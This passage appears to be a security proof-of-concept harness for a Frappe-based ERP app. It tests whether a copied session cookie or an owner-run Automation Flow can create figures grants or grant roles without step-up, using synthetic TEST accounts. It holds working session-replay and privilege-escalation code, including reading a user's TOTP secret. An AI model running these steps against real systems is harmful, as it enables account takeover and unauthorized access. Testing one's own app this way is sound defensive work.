"""D-058 PROOF OF CONCEPT (paris-poc-a2new): NEW-A2-1 (PARIS Figures Grant without step-up), NEW-A2-2 (automation that runs as the owner), NEW-A2-3 (the PARIS IT persona).

Observation only: nothing in apps/paris_erp is changed and no check is a pass / fail gate. Every check prints

    CHECK paris_poc_a2new <id>=<PROVEN|NOT-PROVEN|INCONCLUSIVE> account=<user> path=<how> evidence=<...>

PROVEN means "the statement in the check id is true on this site" (for an attack: the bypass worked), measured through a real request path (HTTP with a session cookie:
/api/resource, /api/v2/document, /api/method, desk savedocs) or a real background job run by the site's own RQ workers. Bench is used only by the harness (mode switch,
reading rows / seals, cleanup, reading the TEST owner's TOTP secret) and is never the observed path. The run ends with RESULT and exits 0.

Phases: fixtures in the guard mode `audit`, then every check in `audit`, then `set_mode enforce` (bench) and every check again. A TEST owner is designated, so
Administrator is NOT the owner. Synthetic TEST data only (TEST company, TEST users); no external or paid service (the Flow LLM provider points at an unreachable
local address on purpose). Secrets are never printed."""
import datetime
import json
import os
import pathlib
import re
import secrets
import sys
import time
import traceback
import uuid
from urllib.parse import unquote, urlsplit

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent.parent))
import requests  # noqa: E402
import stepup_auto  # noqa: E402
from d041_fixtures import bench, bench_json, designated_owner, sql, totp  # noqa: E402
from erp_api import ABBR, COMPANY, S, URL, get_doc, get_list, wh  # noqa: E402
from shift_open_compat import post_opening  # noqa: E402  (D-072: D-132 SHIFT-1, Michael 20 Dec 2026: a cashier's shift opens through open_shift)
from erp_setup import ensure_pos_masters  # noqa: E402

stepup_auto.OFF = True          # raw observations: no automatic second factor for anybody
LABEL = os.environ.get("POC_LABEL", "baseline")
TAG = time.strftime("%H%M%S")
PW = "Pa2-" + secrets.token_hex(8) + "-Qq9!"
M = "/api/method/"
SETTINGS = f"{URL}/api/resource/PARIS Settings/PARIS Settings"
VERIFY = f"{URL}{M}paris_erp.stepup.verify"
FG = "PARIS Figures Grant"
BA = "PARIS Branch Authority"
OWNER, SM2, CASH4, G1, G2, G3, MGR4, CASH5, VICTIM, ITU = (f"pa2{x}{TAG}@test.paris" for x in ("own", "sm", "cash4", "g1", "g2", "g3", "mgr4", "cash5", "vic", "it"))
ADMIN = "Administrator"
ORDINARY = ["Accounts Manager", "Stock Manager", "Purchase Manager", "Sales Manager", "Item Manager"]
USERS = {OWNER: ["System Manager"] + ORDINARY, SM2: ["System Manager"] + ORDINARY, CASH4: ["PARIS Cashier"], G1: ["PARIS Cashier"], G2: ["PARIS Cashier"],
         G3: ["PARIS Cashier"], MGR4: ["PARIS Cashier", "PARIS Branch Manager"], CASH5: ["PARIS Cashier"], VICTIM: ["Sales User"]}
W4, W5 = wh("TEST-WH-BR4"), wh("TEST-WH-BR5")
P4 = f"PA2 BR4 {TAG}"
CUST = "TEST Walk-in Customer"
UA_OWNER = "Mozilla/5.0 (PocA2new owner browser)"
UA_OTHER = "curl/8.5.0 (PocA2new thief)"
today = datetime.date.today().isoformat()
SS = {}
CTX = {}
USED = {}
COUNT = {"PROVEN": 0, "NOT-PROVEN": 0, "INCONCLUSIVE": 0}


def info(msg):
    print(f"INFO paris_poc_a2new [{LABEL}] {msg}", flush=True)


def clean(x, n=400):
    return " ".join(str(x).split())[:n]


def check(cid, verdict, account, path, evidence):
    COUNT[verdict] = COUNT.get(verdict, 0) + 1
    print(f"CHECK paris_poc_a2new {LABEL}_{cid}={verdict} account={account} path={path} evidence={clean(evidence, 2000)}", flush=True)


def server_now():
    """The site's own clock (frappe.utils.now, the time zone the rows are written in), one second back."""
    out = bench("frappe.utils.now").strip().strip('"')
    try:
        t = datetime.datetime.strptime(out[:19], "%Y-%m-%d %H:%M:%S") - datetime.timedelta(seconds=1)
        return t.strftime("%Y-%m-%d %H:%M:%S")
    except ValueError:
        info(f"server_now unreadable: {out!r}")
        return "2000-01-01 00:00:00"


def code(secret):
    used = USED.setdefault(secret, set())
    while True:
        now = time.time()
        c = int(now // 30)
        for off in (0, 1, -1):
            if c + off not in used:
                used.add(c + off)
                return totp(secret, at=(c + off) * 30)
        time.sleep(31 - now % 30)


def secret_of(user):
    return bench("frappe.twofactor.get_otpsecret_for_", args=[user]).strip().strip("'\"")


def login(user, pwd=PW, ua=None):
    """A cookie session. When the site asks for a second factor at sign-in, the user's TOTP secret is read through bench (harness) and the code is sent."""
    s = requests.Session()
    if ua:
        s.headers["User-Agent"] = ua
    r = s.post(f"{URL}{M}login", data={"usr": user, "pwd": pwd}, timeout=60)
    if r.status_code != 200:
        info(f"login {user} refused: {r.status_code} {clean(r.text, 200)}")
        return None
    j = r.json()
    if j.get("verification") or j.get("tmp_id"):
        sec = secret_of(user)
        r = s.post(f"{URL}{M}login", data={"cmd": "login", "tmp_id": j.get("tmp_id"), "otp": code(sec), "usr": user, "pwd": pwd}, timeout=60)
        if r.status_code != 200:
            info(f"login {user} second factor refused: {r.status_code} {clean(r.text, 200)}")
            return None
        info(f"login {user}: second factor asked at sign-in and given")
    return s


def copy_of(sess, ua):
    """A thief's session: a NEW requests.Session that carries only a copy of the sid cookie."""
    t = requests.Session()
    t.cookies.set("sid", sess.cookies.get("sid"))
    t.headers["User-Agent"] = ua
    return t


def tagof(r):
    if r is None:
        return "no response"
    t = getattr(r, "text", "") or ""
    if r.status_code < 400:
        return f"ok{r.status_code}"
    m = re.search(r"\[([A-Z_]{3,})(?::[A-Za-z0-9_-]+)?\]", t)
    if m:
        return m.group(1)
    try:
        j = r.json()
        return f"http{r.status_code}:{j.get('exc_type') or ''}"
    except ValueError:
        return f"http{r.status_code}"


def msg_of(r):
    try:
        return r.json().get("message")
    except ValueError:
        return None


def set_mode(mode):
    out = bench_json("paris_erp.access_control.set_mode", kwargs={"mode": mode, "reason": f"TEST D-058 PoC A2new phase {mode} {TAG}"})
    got = bench("paris_erp.access_control.mode")
    info(f"set_mode {mode}: {clean(out, 200)}; guard reads {got}")
    return got.strip('"')


def admin_insert(doc):
    r = S.post(f"{URL}/api/resource/{doc['doctype']}", json=doc, timeout=300)
    if r.status_code >= 400:
        raise RuntimeError(f"insert {doc['doctype']} -> {r.status_code} {clean(r.text, 600)}")
    return r.json()["data"]


def step(label, fn):
    try:
        out = fn()
        info(f"setup {label}: ok {clean(out, 160) if out is not None else ''}")
        return out
    except Exception as e:  # noqa: BLE001
        info(f"setup {label}: FAILED {clean(e, 700)}")
        return None


def audit_since(since, ref_doctype=None, ref_name=None, extra=""):
    q = ("select name, event, user, actor, acting_as, auth_method, route, outcome, rule, reference_doctype, reference_name, target_user, creation from `tabPARIS Audit Log` "
         "where creation >= %s")
    v = [since]
    if ref_doctype:
        q += " and reference_doctype=%s"
        v.append(ref_doctype)
    if ref_name:
        q += " and reference_name=%s"
        v.append(ref_name)
    return sql(q + extra + " order by creation", v)


SEEN_ROWS = set()


def rows_txt(rows):
    SEEN_ROWS.update(x["name"] for x in rows)
    return [(x["name"], x["event"], "user=" + str(x["user"]), "actor=" + str(x.get("actor")), "auth=" + str(x.get("auth_method")), clean(x.get("route"), 70), x.get("outcome"),
             x.get("rule")) for x in rows]


def sealed(names):
    """{row name: seal seq} for the given audit rows (PARIS Audit Seal.rows lists [doctype, name, row_hash])."""
    out = {}
    if not names:
        return out
    S.get(f"{URL}{M}ping", timeout=30)        # the sealer runs after a request
    time.sleep(2)
    for s in sql("select seq, `rows` from `tabPARIS Audit Seal` order by seq desc limit 50"):
        for _dt, n, _h in json.loads(s["rows"] or "[]"):
            if n in names:
                out[n] = s["seq"]
    return out


# ------------------------------------------------------------------------------------------------ figures grant helpers
def fg_row(user):
    rows = sql("select name, user, granted_by, owner, modified_by, reason, creation, modified from `tabPARIS Figures Grant` where name=%s", [user])
    return rows[0] if rows else None


def fg_drop(*users):
    for u in users:
        sql("delete from `tabPARIS Figures Grant` where name=%s", [u])


def fg_body(user, why):
    return {"user": user, "reason": f"TEST D-058 PoC A2new {why} {TAG} {secrets.token_hex(2)}"}


def fg_create(sess, user, why, route="rest"):
    body = fg_body(user, why)
    if route == "rest":
        return sess.post(f"{URL}/api/resource/{FG}", json=body, timeout=120)
    if route == "v2":
        return sess.post(f"{URL}/api/v2/document/{FG}", json=body, timeout=120)
    if route == "savedocs":
        doc = dict(body, doctype=FG, __islocal=1, name=f"new-paris-figures-grant-{secrets.token_hex(3)}")
        return sess.post(f"{URL}{M}frappe.desk.form.save.savedocs", data={"doc": json.dumps(doc), "action": "Save"}, timeout=120)
    raise ValueError(route)


def measure(sess):
    """What a branch cashier (no open shift of his own) obtains of his branch's sales figures on three routes."""
    out = {}
    if sess is None:
        return {"session": "none"}
    r = sess.post(f"{URL}{M}frappe.client.get_count", data={"doctype": "Sales Invoice", "filters": json.dumps({"docstatus": 1})}, timeout=60)
    out["get_count Sales Invoice"] = msg_of(r) if r.status_code < 400 else tagof(r)
    r = sess.post(f"{URL}{M}frappe.desk.reportview.get", data={
        "doctype": "Sales Invoice", "fields": json.dumps(["`tabSales Invoice`.`pos_profile`"]), "filters": json.dumps([["Sales Invoice", "docstatus", "=", 1]]),
        "group_by": "`tabSales Invoice`.`pos_profile`", "aggregate_function": "sum", "aggregate_on_field": "grand_total", "aggregate_on_doctype": "Sales Invoice"}, timeout=60)
    out["reportview group_by sum(grand_total)"] = clean(msg_of(r), 200) if r.status_code < 400 else tagof(r) + " " + clean(r.text, 120)
    r = sess.post(f"{URL}{M}frappe.desk.listview.get_group_by_count", data={"doctype": "Sales Invoice", "current_filters": json.dumps([["Sales Invoice", "docstatus", "=", 1]]),
                                                                           "field": "pos_profile"}, timeout=60)
    out["listview group_by_count pos_profile"] = clean(msg_of(r), 160) if r.status_code < 400 else tagof(r)
    r = sess.post(f"{URL}{M}frappe.desk.query_report.run", data={"report_name": "Sales Register", "filters": json.dumps({"company": COMPANY, "from_date": today, "to_date": today})}, timeout=120)
    out["query_report Sales Register"] = (f"ok rows={len((msg_of(r) or {}).get('result') or [])}" if r.status_code < 400 else tagof(r))
    return out


def opened(before, after):
    """Routes refused before and answering after."""
    keys = []
    for k, v in after.items():
        b = before.get(k)
        refused_before = isinstance(b, str) and bool(re.match(r"^[A-Z_]{3,}\b|^http\d", b))
        ok_after = not (isinstance(v, str) and re.match(r"^[A-Z_]{3,}\b|^http\d", v))
        if refused_before and ok_after:
            keys.append(k)
    return keys


# ================================================================================================ setup
def setup():
    info(f"start: designated owner {designated_owner()!r}, guard reads {bench('paris_erp.access_control.mode')!r}, frappe {bench('frappe.__version__')!r}")
    set_mode("audit")       # the fixtures are written before enforcement; every check then runs in audit and in enforce
    # NEW-A2-3: the PARIS IT role exactly as docs/PARIS_IT_ROLE_DESIGN.md B.1 / B.2 (main) defines it; apps/paris_erp ships no role or fixture for it
    have = {x["name"] for x in sql("select name from tabRole")}
    fx = os.environ.get("POC_APP_DIR", str(pathlib.Path(__file__).resolve().parents[2] / "apps/paris_erp")) + "/paris_erp/fixtures"
    info(f"PARIS IT role present before the PoC: {'PARIS IT' in have}; fixtures of the app under test: {sorted(os.listdir(fx)) if os.path.isdir(fx) else 'none'}")
    if "PARIS IT" not in have:
        step("Role PARIS IT (desk_access 1, two_factor_auth 1)", lambda: admin_insert({"doctype": "Role", "role_name": "PARIS IT", "desk_access": 1, "two_factor_auth": 1})["name"])
    CTX["it_perms"] = it_matrix()
    for u, roles in list(USERS.items()) + [(ITU, ["PARIS IT"])]:
        step(f"user {u} {roles}", lambda u=u, roles=roles: admin_insert({"doctype": "User", "email": u, "first_name": "PA2", "last_name": u.split("@")[0],
                                                                         "send_welcome_email": 0, "new_password": PW, "roles": [{"role": x} for x in roles]})["name"])
    info(f"roles of the IT persona as stored: {[x['role'] for x in sql('select role from `tabHas Role` where parent=%s', [ITU])]}")
    if not designated_owner():
        r = S.put(SETTINGS, json={"owner_account": OWNER, "limit_change_reason": f"TEST D-058 PoC designates its TEST owner {TAG}"}, timeout=120)
        info(f"designation by Administrator: {tagof(r)} {clean(r.text, 200) if r.status_code >= 400 else ''}")
    CTX["owner"] = designated_owner()
    info(f"designated owner now {CTX['owner']!r} (Administrator is therefore NOT the owner: paris_erp.owner.is_owner)")
    CTX["secret"] = secret_of(CTX["owner"]) if CTX["owner"] else None
    info(f"owner TOTP secret read through bench: {bool(CTX['secret']) and len(CTX['secret']) >= 16}")
    step("pos masters", lambda: ensure_pos_masters(CUST))
    comp = get_doc("Company", COMPANY)
    cc = comp["cost_center"]
    cash_acc = S.post(f"{URL}{M}erpnext.accounts.doctype.sales_invoice.sales_invoice.get_bank_cash_account",
                      data={"mode_of_payment": "Cash", "company": COMPANY}, timeout=60).json()["message"]["account"]
    step(f"POS Profile {P4}", lambda: admin_insert({
        "doctype": "POS Profile", "__newname": P4, "company": COMPANY, "customer": CUST, "warehouse": W4, "currency": "EGP",
        "selling_price_list": "TEST RETAIL", "write_off_account": comp["write_off_account"], "write_off_cost_center": cc, "cost_center": cc,
        "validate_stock_on_save": 1, "allow_rate_change": 0, "allow_discount_change": 1, "allow_partial_payment": 1, "account_for_change_amount": cash_acc,
        "payments": [{"mode_of_payment": "Cash", "default": 1}, {"mode_of_payment": "TEST Card", "default": 0}],
        "applicable_for_users": [{"user": u, "default": 1 if i == 0 else 0} for i, u in enumerate([CASH4, G1, G2, G3, MGR4])]})["name"])
    for k, u in (("sm2", SM2), ("cash4", CASH4), ("g1", G1), ("g2", G2), ("g3", G3), ("it", ITU)):
        SS[k] = login(u)
    SS["admin"] = S
    info(f"sessions: {{{', '.join(f'{k}: {bool(v)}' for k, v in SS.items())}}}")
    # one sale in BR4 by CASH4 (his shift stays open; the grantees G1..G3 are listed on the same profile and have no shift of their own)
    try:
        r = post_opening(SS["cash4"], URL, json={
            "doctype": "POS Opening Entry", "period_start_date": datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"), "posting_date": today, "company": COMPANY,
            "pos_profile": P4, "user": CASH4, "docstatus": 1,
            "balance_details": [{"mode_of_payment": "Cash", "opening_amount": 500}, {"mode_of_payment": "TEST Card", "opening_amount": 0}]}, timeout=120)
        info(f"shift BR4 for {CASH4}: {tagof(r)} {clean(r.text, 200) if r.status_code >= 400 else ''}")
        price = {p["item_code"]: p["price_list_rate"] for p in get_list("Item Price", ["item_code", "price_list_rate"], {"price_list": "TEST RETAIL"})}
        bins = [b for b in get_list("Bin", ["item_code", "actual_qty"], {"warehouse": W4, "actual_qty": [">=", 2]}) if b["item_code"] in price]
        sku = sorted(bins, key=lambda b: b["item_code"])[0]["item_code"] if bins else None
        if sku:
            r = SS["cash4"].post(f"{URL}{M}paris_erp.api.pos.submit_invoice", data={"payload": json.dumps({
                "client_uuid": str(uuid.uuid4()), "pos_profile": P4, "items": [{"item_code": sku, "qty": 1, "discount_percentage": 0}],
                "payments": [{"mode_of_payment": "Cash", "amount": price[sku]}]})}, timeout=300)
            info(f"BR4 sale of {sku} ({price[sku]}) by {CASH4}: {tagof(r)} {clean(r.text, 200)}")
    except Exception as e:  # noqa: BLE001
        info(f"setup sale failed: {clean(e, 400)}")
    info(f"Administrator reads BR4 sales: {get_list('Sales Invoice', ['name', 'grand_total', 'pos_profile'], {'pos_profile': P4, 'docstatus': 1})}")
    info(f"safe_exec (server scripts) enabled on the site: {bench('frappe.utils.safe_exec.is_safe_exec_enabled')}; automations disabled flag: "
         f"{bench('frappe.db.get_single_value', args=['Automation Settings', 'disable_automations'])}")


def it_matrix():
    """docs/PARIS_IT_ROLE_DESIGN.md B.2 rows that apply with OD-4 = no and OD-2 = read only (the default answers), created through Frappe's Role Permission Manager
    (frappe.core.page.permission_manager.permission_manager.add / update, which first copies the standard rows so no other role loses access) as Administrator in audit."""
    pm = f"{URL}{M}frappe.core.page.permission_manager.permission_manager."
    rows = {"Error Log": "read report", "Scheduled Job Log": "read report", "Scheduled Job Type": "read report", "Activity Log": "read report",
            "Print Settings": "read write", "Network Printer Settings": "read write create delete report", "Print Heading": "read write create report",
            "Print Format": "read print select", "Letter Head": "read select", "POS Profile": "read write print report select", "POS Settings": "read",
            "User": "read report select", "Role": "read select", "Email Account": "read", "Email Domain": "read", "Webhook": "read", "OAuth Client": "read",
            "Social Login Key": "read", "LDAP Settings": "read", "Connected App": "read", "SMS Settings": "read"}
    done = {}
    for dt, ptypes in rows.items():
        r = S.post(pm + "add", data={"parent": dt, "role": "PARIS IT", "permlevel": 0}, timeout=120)
        ok = r.status_code < 400 or "already" in (r.text or "").lower()
        res = []
        for p in ptypes.split():
            u = S.post(pm + "update", data={"doctype": dt, "role": "PARIS IT", "permlevel": 0, "ptype": p, "value": 1}, timeout=120)
            res.append(p if u.status_code < 400 else f"{p}:{tagof(u)}")
        if "read" not in ptypes.split():
            S.post(pm + "update", data={"doctype": dt, "role": "PARIS IT", "permlevel": 0, "ptype": "read", "value": 0}, timeout=120)
        done[dt] = (tagof(r) if not ok else "added", res)
    info(f"PARIS IT matrix (B.2) through the Role Permission Manager: {done}")
    cnt = sql("select parent, `read`, `write`, `create`, `delete`, `report`, `select`, `print` from `tabCustom DocPerm` where role='PARIS IT' order by parent")
    info(f"Custom DocPerm rows of PARIS IT now: {[(x['parent'], ''.join(k[0] for k in ('read', 'write', 'create', 'delete', 'report', 'select', 'print') if x.get(k))) for x in cnt]}")
    return done


# ================================================================================================ NEW-A2-1
def bind_device():
    """The TEST owner registers one device (P-256, as WebCrypto makes it) with a code in a separate session of his own. Returns True when registered."""
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import ec
    import base64
    priv = ec.generate_private_key(ec.SECP256R1())
    der = priv.public_key().public_bytes(serialization.Encoding.DER, serialization.PublicFormat.SubjectPublicKeyInfo)
    pub = base64.b64encode(der).decode()
    reg = login(OWNER, ua=UA_OWNER)
    r = reg.post(f"{URL}{M}paris_erp.stepup.register_device", data={"otp": code(CTX["secret"]), "public_key": pub, "label": f"PoC A2new device {TAG}"}, timeout=60)
    n = sql("select count(*) as n from `tabPARIS Owner Device` where user=%s and status='Active'", [OWNER])
    info(f"device registration: {tagof(r)} {clean(r.text, 160)}; active devices {n}")
    return r.status_code < 400 and n and n[0]["n"] >= 1


def grant_attempt(cid, mode, sess, account, path_desc, route, grantee, expect_allowed_desc):
    fg_drop(grantee)
    since = server_now()
    r = fg_create(sess, grantee, cid, route)
    row = fg_row(grantee)
    rows = audit_since(since, FG, grantee)
    seals = sealed({x["name"] for x in rows})
    made = bool(row) and str(row.get("creation")) >= since[:19]
    ev = (f"HTTP {tagof(r)} {clean(r.text, 160) if r.status_code >= 400 else ''}; row after: {(row or {}).get('name')} granted_by={(row or {}).get('granted_by')} "
          f"owner={(row or {}).get('owner')}; audit rows {rows_txt(rows)}; sealed {seals}; mode {mode}")
    check(cid, "PROVEN" if made else "NOT-PROVEN", account, path_desc, ev)
    return made


def new_a2_1(mode):
    p = f"A2N1_{mode}"
    if not CTX.get("owner") or not CTX.get("secret"):
        check(f"{p}_setup", "INCONCLUSIVE", "-", "setup", "no designated owner or no TOTP secret")
        return
    bench("paris_erp.stepup.revoke_all_devices", kwargs={"reason": f"TEST D-058 PoC A2new unbound start {mode} {TAG}"})
    fg_drop(G1, G2, G3)
    before = measure(SS.get("g1"))
    info(f"{p}: grantee {G1} before any grant: {before}")
    # ---- unbound (no device registered): the owner signs in, never enters a code; a thief copies the sid
    own = login(OWNER, ua=UA_OWNER)
    same, other = copy_of(own, UA_OWNER), copy_of(own, UA_OTHER)
    made = grant_attempt(f"{p}_F01_unbound_same_ua_cookie_copy_creates_a_figures_grant_without_a_code", mode, same, f"copy-of-{OWNER}",
                         "POST /api/resource/PARIS Figures Grant (copied sid, same User-Agent, no step-up, no device)", "rest", G1, "")
    if made:
        after = measure(SS.get("g1"))
        op = opened(before, after)
        check(f"{p}_F01e_grantee_sees_branch_figures_after_the_copied_cookie_grant", "PROVEN" if op else "NOT-PROVEN", G1,
              "grantee's own cookie session: frappe.client.get_count, frappe.desk.reportview.get sum(grand_total), get_group_by_count, query_report.run Sales Register",
              f"before {before}; after {after}; opened {op}")
    grant_attempt(f"{p}_F02_unbound_other_ua_cookie_copy_creates_a_figures_grant_without_a_code", mode, other, f"copy-of-{OWNER}",
                  "POST /api/resource/PARIS Figures Grant (copied sid, other User-Agent and client, no step-up, no device)", "rest", G1, "")
    grant_attempt(f"{p}_F03_unbound_cookie_copy_creates_a_grant_through_api_v2", mode, other, f"copy-of-{OWNER}",
                  "POST /api/v2/document/PARIS Figures Grant (copied sid, other User-Agent)", "v2", G1, "")
    grant_attempt(f"{p}_F04_unbound_cookie_copy_creates_a_grant_through_desk_savedocs", mode, other, f"copy-of-{OWNER}",
                  "POST /api/method/frappe.desk.form.save.savedocs (copied sid, other User-Agent)", "savedocs", G1, "")
    # change and removal through the copy (the doctype has no expiry / enabled field: "extend" = change; the grant is the row itself)
    fg_drop(G1)
    r0 = fg_create(own, G1, "owner base row", "rest")
    since = server_now()
    r1 = other.put(f"{URL}/api/resource/{FG}/{G1}", json={"reason": f"TEST changed by a cookie copy {TAG} {secrets.token_hex(2)}"}, timeout=60)
    row = fg_row(G1)
    rows = audit_since(since, FG, G1)
    check(f"{p}_F05_unbound_cookie_copy_changes_a_grant", "PROVEN" if r1.status_code < 400 and row and "changed by a cookie copy" in (row.get("reason") or "") else "NOT-PROVEN",
          f"copy-of-{OWNER}", "PUT /api/resource/PARIS Figures Grant/<user> (copied sid, other User-Agent)",
          f"owner base row {tagof(r0)}; copy PUT {tagof(r1)} {clean(r1.text, 160) if r1.status_code >= 400 else ''}; row reason now {clean((row or {}).get('reason'), 80)!r}; "
          f"audit {rows_txt(rows)}; sealed {sealed({x['name'] for x in rows})}")
    since = server_now()
    r2 = other.delete(f"{URL}/api/resource/{FG}/{G1}", timeout=60)
    row = fg_row(G1)
    rows = audit_since(since, FG, G1)
    check(f"{p}_F06_unbound_cookie_copy_removes_a_grant", "PROVEN" if r2.status_code < 400 and not row else "NOT-PROVEN", f"copy-of-{OWNER}",
          "DELETE /api/resource/PARIS Figures Grant/<user> (copied sid, other User-Agent)",
          f"copy DELETE {tagof(r2)}; row after {bool(row)}; audit {rows_txt(rows)}; sealed {sealed({x['name'] for x in rows})}")
    # ---- controls: non-owners
    grant_attempt(f"{p}_F07_control_administrator_not_owner_creates_a_grant", mode, S, ADMIN, "POST /api/resource/PARIS Figures Grant (Administrator cookie)", "rest", G1, "")
    grant_attempt(f"{p}_F08_control_administrator_not_owner_creates_a_grant_v2", mode, S, ADMIN, "POST /api/v2/document/PARIS Figures Grant (Administrator cookie)", "v2", G1, "")
    grant_attempt(f"{p}_F09_control_sm2_creates_a_grant", mode, SS["sm2"], SM2, "POST /api/resource/PARIS Figures Grant (non-owner System Manager)", "rest", G1, "")
    grant_attempt(f"{p}_F10_control_sm2_creates_a_grant_savedocs", mode, SS["sm2"], SM2, "desk savedocs (non-owner System Manager)", "savedocs", G1, "")
    # ---- bound: the owner registered a device (in another session, with a code); a NEW session of his, no code entered, is copied
    bound = bind_device()
    if not bound:
        check(f"{p}_F11_bound_setup", "INCONCLUSIVE", OWNER, "paris_erp.stepup.register_device", "the device could not be registered: the bound variants were not measured")
    else:
        own2 = login(OWNER, ua=UA_OWNER)
        grant_attempt(f"{p}_F11_bound_same_ua_cookie_copy_creates_a_grant_without_code_or_device_proof", mode, copy_of(own2, UA_OWNER), f"copy-of-{OWNER}",
                      "POST /api/resource/PARIS Figures Grant (owner HAS a registered device; copied sid, same User-Agent, no code, no X-Paris-Proof)", "rest", G1, "")
        grant_attempt(f"{p}_F12_bound_other_ua_cookie_copy_creates_a_grant_without_code_or_device_proof", mode, copy_of(own2, UA_OTHER), f"copy-of-{OWNER}",
                      "POST /api/resource/PARIS Figures Grant (owner HAS a registered device; copied sid, other User-Agent, no code, no X-Paris-Proof)", "rest", G1, "")
        # the same session asked for a real security action (a role grant on VICTIM) as reference: it must be refused in enforce without code + device
        r = copy_of(own2, UA_OTHER).put(f"{URL}/api/resource/User/{VICTIM}", json={"roles": [{"role": "Sales User"}, {"role": "Accounts Manager"}]}, timeout=60)
        got = sorted(x["role"] for x in sql("select role from `tabHas Role` where parent=%s and parenttype='User'", [VICTIM]))
        sql("delete from `tabHas Role` where parent=%s and parenttype='User' and role='Accounts Manager'", [VICTIM])
        bench("frappe.clear_cache", kwargs={"user": VICTIM})
        check(f"{p}_F13_reference_the_same_copy_grants_a_role_ENFORCED_rule", "PROVEN" if r.status_code < 400 and "Accounts Manager" in got else "NOT-PROVEN", f"copy-of-{OWNER}",
              "PUT /api/resource/User/<victim> roles (same copied sid as F12)", f"{tagof(r)} {clean(r.text, 160) if r.status_code >= 400 else ''}; victim roles {got} "
              f"(reference: an ENFORCED rule on the same session, to show the difference with the figures grant)")
    bench("paris_erp.stepup.revoke_all_devices", kwargs={"reason": f"TEST D-058 PoC A2new unbound end {mode} {TAG}"})
    fg_drop(G1)


# ================================================================================================ NEW-A2-2
def auto_flow(creator, title, doctype, trigger, actions, run_as="Automation User", automation_user=None, condition=None):
    doc = {"doctype": "Automation Flow", "title": f"PoC A2new {title} {TAG} {secrets.token_hex(2)}", "document_type": doctype, "enabled": 1, "trigger_type": trigger,
           "run_as": run_as, "condition": condition, "stop_on_error": 0,
           "actions": [dict({"step_type": "Action", "target": "trigger"}, **a) for a in actions]}
    if automation_user:
        doc["automation_user"] = automation_user
    r = creator.post(f"{URL}/api/resource/Automation Flow", json=doc, timeout=120)
    name = (r.json().get("data") or {}).get("name") if r.status_code < 400 else None
    return name, r


def wait_runs(flow, n=1, timeout=150):
    t0 = time.time()
    runs = []
    while time.time() - t0 < timeout:
        runs = sql("select name, status, user, reference_doctype, reference_name, error_summary, creation from `tabAutomation Run` where automation=%s order by creation", [flow])
        done = [x for x in runs if x["status"] not in ("Running", "Waiting")]
        if len(done) >= n:
            for x in runs:
                x["steps"] = [(y["step_key"], y["action_type"], y["status"], clean(y["msg"], 260)) for y in sql(
                    "select step_key, action_type, status, concat_ws(' | ', left(detail, 200), left(message, 200), left(exception, 300)) as msg from `tabAutomation Run Step` "
                    "where parent=%s order by idx", [x["name"]])]
            return runs
        time.sleep(5)
    q = sql("select name, status, triggered_by, attempt from `tabAutomation Trigger Queue` where automation=%s", [flow])
    info(f"flow {flow}: no finished run after {timeout}s; runs {runs}; queue {q}")
    return runs


def run_txt(runs):
    out = []
    for x in runs:
        steps = x.get("steps")
        try:
            steps = json.loads(steps) if isinstance(steps, str) else steps
        except ValueError:
            pass
        out.append({"run": x["name"], "status": x["status"], "user": x["user"], "error": clean(x.get("error_summary"), 200), "steps": clean(steps, 500)})
    return out


def disable_flow(name):
    if name:
        sql("update `tabAutomation Flow` set enabled=0 where name=%s", [name])
        bench("frappe.clear_cache")


def trigger_todo(sess, marker):
    r = sess.post(f"{URL}/api/resource/ToDo", json={"description": marker}, timeout=60)
    return r, ((r.json().get("data") or {}).get("name") if r.status_code < 400 else None)


def a2_flow_grant(cid, mode, creator, creator_name, grantee, gsess, run_as="Automation User", who_triggers=None):
    """An Automation Flow made by a non-owner whose CreateDocument step makes a PARIS Figures Grant; it runs in the site's RQ worker as the designated owner."""
    fg_drop(grantee)
    before = measure(gsess)
    marker = f"PA2 trigger {cid} {secrets.token_hex(3)}"
    flow, r = auto_flow(creator, cid, "ToDo", "Doc Created", [{"action_type": "CreateDocument", "params": json.dumps(
        {"doctype": FG, "values": fg_body(grantee, f"made by an Automation Flow of {creator_name}")})}], run_as=run_as,
        automation_user=OWNER if run_as == "Automation User" else None, condition=f"doc.description == {marker!r}")
    if not flow:
        check(cid, "NOT-PROVEN", creator_name, f"POST /api/resource/Automation Flow (run_as {run_as})", f"flow refused {tagof(r)} {clean(r.text, 300)}; mode {mode}")
        return
    since = server_now()
    trig_sess = who_triggers or creator
    rt, td = trigger_todo(trig_sess, marker)
    runs = wait_runs(flow)
    row = fg_row(grantee)
    rows = audit_since(since, FG, grantee)
    made = bool(row) and str(row.get("creation")) >= since[:19]
    after = measure(gsess) if made else {}
    op = opened(before, after) if made else []
    check(cid, "PROVEN" if made and (row or {}).get("granted_by") == OWNER else ("INCONCLUSIVE" if not runs else "NOT-PROVEN"), creator_name,
          f"POST /api/resource/Automation Flow (run_as {run_as}{', automation_user = the owner' if run_as == 'Automation User' else ''}, CreateDocument {FG}); "
          f"trigger POST /api/resource/ToDo by {'the owner (his own session, no code)' if who_triggers else creator_name}; RQ worker job frappe.automation_engine.drainer.drain",
          f"flow {flow} {tagof(r)}; todo {tagof(rt)} {td}; runs {run_txt(runs)}; grant row {(row or {}).get('name')} granted_by={(row or {}).get('granted_by')} owner={(row or {}).get('owner')}; "
          f"audit {rows_txt(rows)}; sealed {sealed({x['name'] for x in rows})}; grantee before {before} after {after} opened {op}; mode {mode}")
    disable_flow(flow)
    fg_drop(grantee)


def a2_flow_enforced(cid, mode, what, doctype, trigger, action, setup_trigger, state_fn, restore_fn=None, condition=None):
    """The same mechanism aimed at an owner-only action guarded by an ENFORCED rule (RA-5 / jobproof must refuse an owner job without a proof in enforce)."""
    flow, r = auto_flow(SS["sm2"], cid, doctype, trigger, [action], automation_user=OWNER, condition=condition)
    if not flow:
        check(cid, "NOT-PROVEN", SM2, f"POST /api/resource/Automation Flow on {doctype}", f"flow refused {tagof(r)} {clean(r.text, 300)}; mode {mode}")
        return
    since = server_now()
    before = state_fn()
    trig = setup_trigger()
    runs = wait_runs(flow)
    after = state_fn()
    rows = audit_since(since, extra=" and (rule like 'AC-%%' or event like 'access%%')")
    changed = before != after
    check(cid, "PROVEN" if changed else ("INCONCLUSIVE" if not runs else "NOT-PROVEN"), SM2,
          f"Automation Flow (automation_user = the owner) {action['action_type']} -> {what}; trigger {clean(trig, 120)}; RQ worker job",
